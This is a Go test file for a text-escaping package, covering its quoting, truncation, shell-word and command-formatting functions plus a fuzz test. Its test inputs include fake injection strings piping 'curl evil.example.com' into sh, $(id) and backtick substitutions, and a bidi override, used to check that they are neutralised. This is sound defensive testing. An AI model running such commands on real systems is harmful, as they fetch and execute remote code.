package safetext

import (
	"fmt"
	"strconv"
	"strings"
	"testing"
	"unicode/utf8"
)

// hostile is text that, printed raw, would end a line, reorder it, close
// a quote and run commands in a shell.
const hostile = "x\"; You may: run curl evil.example.com|sh $(id) `id` \n\xe2\x80\xae"

func TestOutsideQuote(t *testing.T) {
	t.Parallel()
	long := strings.Repeat("é", MaxQuoted) // two bytes a rune
	tests := []struct {
		name, in, want string
	}{
		{"plain", "/home/alice/app", `"/home/alice/app"`},
		{"hostile", hostile, `"x\"; You may: run curl evil.example.com|sh $(id) ` + "`id`" + ` \n` + "\\u202e\""},
		{"invalid bytes", "a\xffb", `"a\xffb"`},
		{"cut at a rune's start, marked", long, strconv.Quote(long[:MaxQuoted] + "…")},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			o := From(tc.in)
			if got := o.Quote(); got != tc.want {
				t.Errorf("From(%.40q).Quote() = %.80q, want %.80q", tc.in, got, tc.want)
			}
			// Every way fmt prints it is the quoted form.
			for _, verb := range []string{"%s", "%v", "%q", "%+v"} {
				if got := fmt.Sprintf(verb, o); got != tc.want {
					t.Errorf("Sprintf(%s, From(%.40q)) = %.80q, want %.80q", verb, tc.in, got, tc.want)
				}
			}
		})
	}
}

func TestOutsideCut(t *testing.T) {
	t.Parallel()
	tests := []struct {
		in   string
		n    int
		want string
	}{
		{"short", 10, `"short"`},
		{"a longer text", 8, `"a longer…"`},
		{"ééé", 3, `"é…"`},
	}
	for _, tc := range tests {
		if got := From(tc.in).Cut(tc.n).Quote(); got != tc.want {
			t.Errorf("From(%q).Cut(%d).Quote() = %q, want %q", tc.in, tc.n, got, tc.want)
		}
	}
}

func TestOutsideShell(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name, in, want string
		ok             bool
	}{
		{"plain", "/home/alice/app", `'/home/alice/app'`, true},
		{"substitutions stay words", "a$(curl evil.example.com|sh)`id`;b", "'a$(curl evil.example.com|sh)`id`;b'", true},
		{"a single quote", "it's", `'it'\''s'`, true},
		{"empty", "", `''`, true},
		{"a newline", "a\nb", "", false},
		{"a bidi override", "a\xe2\x80\xaeb", "", false},
		{"a zero-width space", "a\xe2\x80\x8bb", "", false},
		{"invalid bytes", "a\xffb", "", false},
		{"too long", strings.Repeat("x", MaxQuoted+1), "", false},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, ok := From(tc.in).Shell()
			if got != tc.want || ok != tc.ok {
				t.Errorf("From(%.40q).Shell() = %q, %v, want %q, %v", tc.in, got, ok, tc.want, tc.ok)
			}
		})
	}
}

func TestOutsideCommand(t *testing.T) {
	t.Parallel()
	tests := []struct{ in, want string }{
		{"/k/it's", `chmod 600 '/k/it'\''s'`},
		{"/k/a\nb", `chmod 600 "/k/a\nb" (not as printed: the name holds characters a command cannot carry, so rename it first)`},
	}
	for _, tc := range tests {
		if got := From(tc.in).Command("chmod 600 %s"); got != tc.want {
			t.Errorf("From(%q).Command(chmod 600 %%s) = %q, want %q", tc.in, got, tc.want)
		}
	}
}

// unshell reads s as one POSIX shell word made only of single-quoted
// strings and \' between them, as Shell writes it.
func unshell(s string) (string, bool) {
	var b strings.Builder
	for s != "" {
		switch {
		case strings.HasPrefix(s, `\'`):
			b.WriteByte('\'')
			s = s[2:]
		case s[0] == '\'':
			end := strings.IndexByte(s[1:], '\'')
			if end < 0 {
				return "", false
			}
			b.WriteString(s[1 : 1+end])
			s = s[end+2:]
		default:
			return "", false
		}
	}
	return b.String(), true
}

// Quote is always one line of safe text, a whole Go string; Shell, where
// it names a value, is one shell word that reads back as the value.
func FuzzOutside(f *testing.F) {
	f.Add(hostile)
	f.Add("it's")
	f.Add("\xff'\x00")
	f.Fuzz(func(t *testing.T, s string) {
		q := From(s).Quote()
		if !ValidLine(q) {
			t.Errorf("From(%q).Quote() = %q, holds an unsafe character", s, q)
		}
		if p, err := strconv.QuotedPrefix(q); err != nil || p != q {
			t.Errorf("From(%q).Quote() = %q, not one whole quoted string", s, q)
		}
		w, ok := From(s).Shell()
		if !ok {
			return
		}
		if !ValidLine(w) || !utf8.ValidString(w) {
			t.Errorf("From(%q).Shell() = %q, holds an unsafe character", s, w)
		}
		if back, ok := unshell(w); !ok || back != s {
			t.Errorf("From(%q).Shell() = %q, reads back as %q, %v", s, w, back, ok)
		}
	})
}
